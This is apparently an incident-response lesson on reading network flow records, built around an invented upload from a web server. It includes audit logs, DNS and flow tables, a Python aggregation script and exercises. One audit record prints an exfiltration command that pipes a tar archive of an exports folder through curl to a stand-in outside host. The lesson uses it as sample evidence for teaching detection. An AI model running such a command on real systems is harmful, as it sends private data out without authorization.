## Flow Records: Conversations Without Content

### Advance Organizer

**Where you are.** In ch03.it01, a DNS query log showed which name a machine asked about and what answer came back, but not whether the machine then connected to that address.

**What this unit solves.** A **flow record** is a log row that summarizes network traffic between two endpoints. It helps answer four questions:

- Who talked to whom?
- When, and for how long?
- How much data moved?
- Which way did it move?

It does not record what was said. A phone bill is a useful comparison, since it lists numbers, times and durations but no words. The comparison breaks in one place: a phone bill has one line per call, while a flow log can have many lines for one connection.

| Evidence source | Main question it answers |
| --- | --- |
| Linux audit records | Which program ran, with what arguments? |
| DNS query log | Which name was looked up? |
| **Flow records** | **How much traffic went where, and when?** |
| Cloud API audit log | Which cloud actions did a principal request? |

> [!question] Entry Prediction  
> A server's flow log shows six rows involving one outside address within about two minutes.
>
> 1. How many times did the server connect to that address?
> 2. Can the rows tell you which files were sent?
>
> Commit to both answers before reading on.

> [!check]- Answer & Why
>
> 1. **You cannot tell from the row count.** Six rows can easily be one connection, because a logger may write each direction separately and cut a long connection into time slices.
> 2. **No.** A flow record has counters and addresses, with no field for file names or contents.

### Intuition to Formalism (Concreteness Fading)

#### Step 1: Concrete records from one incident

A **packet** is one small chunk of data traveling over a network. It has a **header** (addressing information) and a **payload** (the content being carried). A flow logger watches packets go by, reads header information, and keeps running totals.

The server `web-01` has address `10.0.4.17`. All names, addresses and records here are invented. The layouts are simplified, and all times are UTC on 2026-03-14.

**Linux audit records** show a shell started by the web application, with two child processes:

```text
14:02:10  execve  pid=3301 ppid=2210  uid=33  argv: sh -c "tar c /srv/app/exports | curl -T - https://files.updates-cdn.example/u"
14:02:10  execve  pid=3302 ppid=3301  uid=33  argv: tar c /srv/app/exports
14:02:10  execve  pid=3303 ppid=3301  uid=33  argv: curl -T - https://files.updates-cdn.example/u
```

In words: `tar` bundles a folder into one stream, and `curl` uploads that stream.

**DNS query log:**

```text
14:02:11  client=10.0.4.17  qname=files.updates-cdn.example  qtype=A  answer=203.0.113.50  rcode=NOERROR
```

**Flow log.** `TCP` is a common method for carrying a two-way connection, in which both sides send packets. `MB` here means 1,000,000 bytes.

| Row | Start–end | Source address : port | Destination address : port | Protocol | Packets | Bytes |
| --- | --- | --- | --- | --- | --- | --- |
| R1 | 14:02:11–14:02:59 | 10.0.4.17 : 49812 | 203.0.113.50 : 443 | TCP | 104,000 | 150,000,000 |
| R2 | 14:02:11–14:02:59 | 203.0.113.50 : 443 | 10.0.4.17 : 49812 | TCP | 52,000 | 3,000,000 |
| R3 | 14:02:30–14:02:31 | 198.51.100.23 : 55310 | 10.0.4.17 : 443 | TCP | 12 | 1,800 |
| R4 | 14:02:30–14:02:31 | 10.0.4.17 : 443 | 198.51.100.23 : 55310 | TCP | 40 | 48,000 |
| R5 | 14:03:00–14:03:59 | 10.0.4.17 : 49812 | 203.0.113.50 : 443 | TCP | 139,000 | 200,000,000 |
| R6 | 14:03:00–14:03:59 | 203.0.113.50 : 443 | 10.0.4.17 : 49812 | TCP | 69,000 | 4,000,000 |
| R7 | 14:04:00–14:04:25 | 10.0.4.17 : 49812 | 203.0.113.50 : 443 | TCP | 43,000 | 62,000,000 |
| R8 | 14:04:00–14:04:25 | 203.0.113.50 : 443 | 10.0.4.17 : 49812 | TCP | 22,000 | 1,300,000 |

#### Step 2: Worked example, from rows to conversations

**A. Find the five-tuple.** The **five-tuple** is the set of five values that identifies a flow: source address, source port, destination address, destination port, and protocol. R1, R5 and R7 have identical five-tuples.

**B. Pair the mirror image.** R2 has the same values with source and destination swapped. It is the return direction. So R1, R2, R5, R6, R7 and R8 form **one conversation**. R3 and R4 form a second one.

**C. Work out who likely started it.** A server waits on a **listening port**. A client usually uses a temporary high-numbered port picked by its operating system. Here `web-01` used 49812 and the remote side used 443, the conventional port for secure web traffic. So `web-01` was likely the client. This is a strong clue, not proof.

**D. Measure duration.** Take the earliest start and the latest end: 14:02:11 to 14:04:25, which is 134 seconds.

**E. Add bytes separately for each direction.** These are **directional byte counts**.

$$
\text{sent by web-01} = 150 + 200 + 62 = 412 \text{ MB}
$$

$$
\text{received by web-01} = 3 + 4 + 1.3 = 8.3 \text{ MB}
$$

**F. Say only what is supported.** "`web-01` held a connection with `203.0.113.50` on port 443 for 134 seconds, sending 412 MB and receiving 8.3 MB."

#### Step 3: Representation, joining the evidence

```mermaid
flowchart LR
    P["Audit record 14:02:10<br/>curl, pid 3303<br/>names files.updates-cdn.example"]
    D["DNS log 14:02:11<br/>that name resolved<br/>to 203.0.113.50"]
    F["Flow records 14:02:11 to 14:04:25<br/>412 MB sent to 203.0.113.50<br/>8.3 MB received"]
    P -->|"join on name and time"| D
    D -->|"join on address, client and time"| F
    P -.->|"no PID in flow row, so this link is inferred"| F
```

The audit record shows what `curl` was told to do. The flow rows show how much traffic actually moved. Neither one alone does both.

The dotted line matters. A network flow row has no process ID. Linking it to PID 3303 is a time-bounded match across sources: strong here, but still an inference. Some host sensors using eBPF can record the process with the connection, which makes the link direct.

#### Step 4: Egress versus ingress

**Egress** is traffic leaving a boundary. **Ingress** is traffic entering it. You must say which boundary you mean: one machine, or a whole company network.

```mermaid
flowchart LR
    subgraph N["Company network boundary"]
        W["web-01<br/>10.0.4.17"]
        A["internal app server<br/>10.0.7.9"]
    end
    X["outside address<br/>203.0.113.50"]
    W -->|"egress from web-01 AND from the network"| X
    W -->|"egress from web-01, stays inside the network"| A
```

Direction belongs to the **bytes**, not to whoever started the connection. R4 is egress from `web-01` even though the visitor at `198.51.100.23` started that conversation, because a server's replies leave the server.

#### Step 5: The invariant rule

> A flow record is **metadata** (data about traffic): a five-tuple, a time window, and counts. To read it:
>
> 1. Group rows with the same or mirrored five-tuple that are close in time into one conversation.
> 2. Decide which side is yours.
> 3. Sum bytes per direction.
> 4. Take latest end minus earliest start.
> 5. Claim nothing about content or intent from the row alone.

Formats differ. NetFlow and IPFIX (formats commonly emitted by network equipment) and cloud VPC flow logs (a cloud provider's record of traffic on its virtual network) often use one row per direction. Zeek, an open-source network monitor, writes a `conn.log` that puts both directions in one row with two byte counters. Check which you have before adding anything.

### First-Principles Mechanism & Misconceptions

#### Why the rows look this way

The logger keeps a table in memory, keyed by five-tuple. Each packet adds to a counter. A row is written when the logger's reporting window closes or the flow goes quiet, depending on the product.

This design trades detail for cost. A row of roughly a hundred bytes can stand for hundreds of thousands of packets, so it is affordable to keep records for far more traffic, and for longer, than if you saved every packet.

#### Misconception 1: "A flow log contains the packet contents"

**Predict:** An analyst says, "Open R5 and see which customer records left."

**Refute:** R5 holds a time window, a five-tuple and two counts. Its 200 MB count describes content that the row never stored.

**Repair:** Get content clues elsewhere. The `tar` arguments point to `/srv/app/exports`. File evidence on the host can help establish what was in that folder.

Also, **412 MB of traffic is not 412 MB of files.** Byte counters commonly include header bytes, resent packets add to the total, and compressed data can represent larger original files.

#### Misconception 2: "One flow row equals one attacker action"

**Predict:** "R1, R5 and R7 are three separate uploads."

**Refute:** One `curl` process made one upload. It appears as three outbound rows because it crossed reporting windows, and three more rows carry the return traffic.

**Repair:** Count conversations, not rows. Even then, a conversation is not an action. One long remote-control session could carry dozens of commands, while reading a local file creates no network flow at all.

#### A small streaming pipeline

**Streaming** means handling each row as it arrives. This program assumes one JSON row per line and one machine in `OURS`.

```python
import json, sys

OURS = {"10.0.4.17"}                  # which side of the boundary is ours
talks = {}                            # one entry per conversation

for line in sys.stdin:                # handle one flow row at a time
    r = json.loads(line)
    if r["src"] in OURS:              # this row's bytes are leaving us
        key = (r["src"], r["sport"], r["dst"], r["dport"], r["proto"])
        way = "sent"
    elif r["dst"] in OURS:            # this row's bytes are arriving: flip the key
        key = (r["dst"], r["dport"], r["src"], r["sport"], r["proto"])
        way = "received"
    else:
        continue                      # neither end is ours
    # fetch this conversation's totals, creating them the first time
    t = talks.setdefault(key, {"sent": 0, "received": 0,
                               "start": r["start"], "end": r["end"]})
    t[way] += r["bytes"]
    t["start"] = min(t["start"], r["start"])   # same-format UTC text sorts by time
    t["end"] = max(t["end"], r["end"])

for key, t in talks.items():
    print(key, t)
```

This version prints only after the input ends. A live version must also emit and remove conversations that have gone quiet. Otherwise the table keeps growing, and a later reuse of the same five-tuple gets merged with the old one. Flow rows are also written after the traffic they describe, then delivered with further delay, so alerts lag the event.

#### Boundary conditions

- **Missing rows are possible.** Loggers can drop data under load, and some record only a sample of packets. "No row" does not prove "no traffic."
- **Coverage varies.** For example, AWS VPC Flow Logs leave out traffic to the instance metadata address `169.254.169.254` and queries to the Amazon-provided DNS server.
- **Relays change what you see.** If traffic passes through an intermediary such as a proxy, the destination in your row may be the relay, not the final recipient.
- **A rejected row is an attempt.** If a log marks traffic `REJECT`, it was blocked at that control. It does not show data delivered.

#### Why one blocked address is not a durable detection

Blocking `203.0.113.50` may stop this upload path, but the attacker can move to another address. A rule that matches only that value then stays silent. Flow data also lets you describe behavior, such as "a web server started a connection to an outside address and sent a large volume."

Behavior rules need limits too. More flow logs give you more rows to examine, but not automatically better answers. You still need to know which side is yours and what each machine usually does.

> [!question] Faded Example 1: Read a database server's rows  
> `db-01` is `10.0.4.22`. Every address starting with `10.` here is inside the company network. Port 5432 is the conventional port for the PostgreSQL database.
>
| Start–end | Source : port | Destination : port | Bytes |
| --- | --- | --- | --- |
| 09:15:05–09:15:59 | 10.0.7.9 : 51544 | 10.0.4.22 : 5432 | 900,000 |
| 09:15:05–09:15:59 | 10.0.4.22 : 5432 | 10.0.7.9 : 51544 | 80,000,000 |
| 09:16:00–09:16:35 | 10.0.7.9 : 51544 | 10.0.4.22 : 5432 | 500,000 |
| 09:16:00–09:16:35 | 10.0.4.22 : 5432 | 10.0.7.9 : 51544 | 40,000,000 |
>
> All four use TCP. State the likely client, the duration, the bytes in each direction, and whether this is egress.

> [!check]- Answer & Why
>
> - **Client:** `10.0.7.9`, likely, because it uses the temporary port and `db-01` uses the service port.
> - **Duration:** 09:15:05 to 09:16:35 is 90 seconds.
> - **Bytes:** `db-01` sent $80 + 40 = 120$ MB and received $0.9 + 0.5 = 1.4$ MB.
> - **Egress:** Yes from `db-01`, no from the company network, because both ends are inside it.
>
> The rows do not show which queries ran or which records were returned.

> [!question] Faded Example 2: What would a volume rule cost?  
> A rule alerts on any conversation sending over 100 MB outside. In one day there are 200,000 conversations, of which 5 are real data theft. The rule catches 4 of those 5 and flags 0.5% of the innocent ones. What are the false positive count and the precision?

> [!check]- Answer & Why  
> Innocent conversations: $200{,}000 - 5 = 199{,}995$.
>
> False positives: $199{,}995 \times 0.005 \approx 1{,}000$.
>
> $$
> \text{precision} = \frac{4}{4 + 1000} \approx 0.4\%
> $$
>
> About 1 alert in 251 is real. Theft is so uncommon that even a small false positive rate produces far more false alerts than true ones. Adding context, such as which program ran or what that machine usually sends, may cut false positives. Test that any such change does not also lose the true cases.

### Contrasting Cases

| Case | What you see | Who likely started it | What it supports | What it does not support |
| --- | --- | --- | --- | --- |
| Upload from `web-01` | Our temporary port to outside port 443; 412 MB sent | Our server | A large outbound transfer | Which bytes came from which file |
| Visitor downloads a report | Outside temporary port to our port 443; large volume sent by us | Visitor | A server answering a client | Theft, based on egress volume alone |
| Long quiet session | Our temporary port to outside port 8443; 40 minutes; a few kilobytes each way | Our server | A long-lived connection | That it is harmless, or that it is a reverse shell |
| One `REJECT` row | Our server to an internal port 22 | Our server, likely | A blocked attempt | A successful login |

Note the third case. In a reverse shell, the victim starts the connection but the remote side issues the commands. "We connected out" does not tell you who was in control, and a small byte count does not mean small harm.

**Non-examples.** A DNS log row is not a flow record: it shows a lookup, with no transfer counts for the later connection. A **packet capture** (a saved copy of the packets themselves) is not one either: it can hold payload bytes, although they may be unreadable if encrypted.

### Exit Check (Unassisted Production)

> [!question] 1. Mechanism recall  
> Without looking back, explain two separate reasons why one connection can produce many flow rows.

> [!check]- Answer & Why  
> **Direction:** many formats write one row for each way, with source and destination swapped.
>
> **Time slicing:** the logger writes totals when a reporting window closes or a timeout is reached, so a long connection spans several rows. Both come from how the logger counts, not from anything extra the attacker did.

> [!question] 2. Discrimination  
> A conversation shows 50 MB sent from `10.0.4.17` to an outside address on port 443. Which claims do the flow rows alone support?
>
> - (a) About 50 MB of traffic left the server toward that address.
> - (b) The traffic was a web upload of a database backup.
> - (c) `curl` sent it.
> - (d) The attacker performed one action.

> [!check]- Answer & Why  
> Only **(a)**.
>
> - (b) is about content and purpose. A port number is a convention, and any program can use port 443.
> - (c) needs host evidence, because the row has no process ID or program path.
> - (d) confuses a conversation with an action.

> [!question] 3. Novel transfer  
> It is 02:39. A laptop's address is `10.0.8.30`. These TCP rows have arrived.
>
| Window | Source : port | Destination : port | Bytes |
| --- | --- | --- | --- |
| 02:00–02:10 | 10.0.8.30 : 50122 | 192.0.2.44 : 8443 | 6,000 |
| 02:10–02:20 | 10.0.8.30 : 50122 | 192.0.2.44 : 8443 | 5,500 |
| 02:20–02:30 | 10.0.8.30 : 50122 | 192.0.2.44 : 8443 | 1,900,000 |
| 02:30–02:38 | 10.0.8.30 : 50122 | 192.0.2.44 : 8443 | 7,000 |
>
> Matching return rows total 40,000 bytes. A teammate says: "Four separate thefts. Power the laptop off now." Write your correction and your next steps.

> [!check]- Answer & Why  
> **Correct the reading.** The identical five-tuple and back-to-back windows indicate one conversation of about 38 minutes, with about 1.9 MB sent and 40 KB received. Volume rose during 02:20–02:30. That is worth checking against host activity, but it does not prove theft.
>
> **Do not power off as the first move.** Shutting down ends the processes and the socket, and loses evidence held only in memory. That evidence may be your only way to name the program behind port 50122.
>
> **Next steps:**
>
> 1. Record which process holds the socket, with its process ID, start time, executable path and ancestors.
> 2. Cut the laptop's network access from outside the laptop, keeping it powered on. If serious data loss is actively underway, do this first, then examine the machine.
> 3. Verify that traffic stopped. Some firewall changes affect only new connections, and flow rows arrive late, so check the host or firewall as well.
> 4. Search for other machines talking to that address, without treating the address as the only sign of this attacker.

> [!question] 4. Spiral link to ch00.it03  
> A server listens on port 443 and serves thousands of clients at once. Why do their flow records not collapse into one conversation?

> [!check]- Answer & Why  
> A connection is identified by **both** endpoints plus the protocol, not by the server's port alone. All the clients share the server address and port 443, but each connection differs in client address, client port, or both. That gives each its own five-tuple.

### Retention Anchors

**Primitives**

- **Five-tuple:** source address, source port, destination address, destination port, protocol.
- **Directional byte counts:** how much traffic went each way.
- **Egress / ingress:** leaving or entering a boundary that you name.

**Causal edges**

- Logger counts packets → row keeps totals and no payload.
- Separate directions plus reporting windows → one connection becomes many rows.
- Mirrored five-tuples, close in time → one conversation.
- Server replies leave the server → egress can be large when a client started the connection.
- No process ID in the row → host evidence is needed to name the sender.

**Refuted**

- "Flow logs show contents." They show who, when, how much and which way.
- "One row is one attacker action." Rows are accounting slices.
- "Block the address and detection is done." The address can change.
- "Power off first." That can destroy the evidence linking a connection to a process.
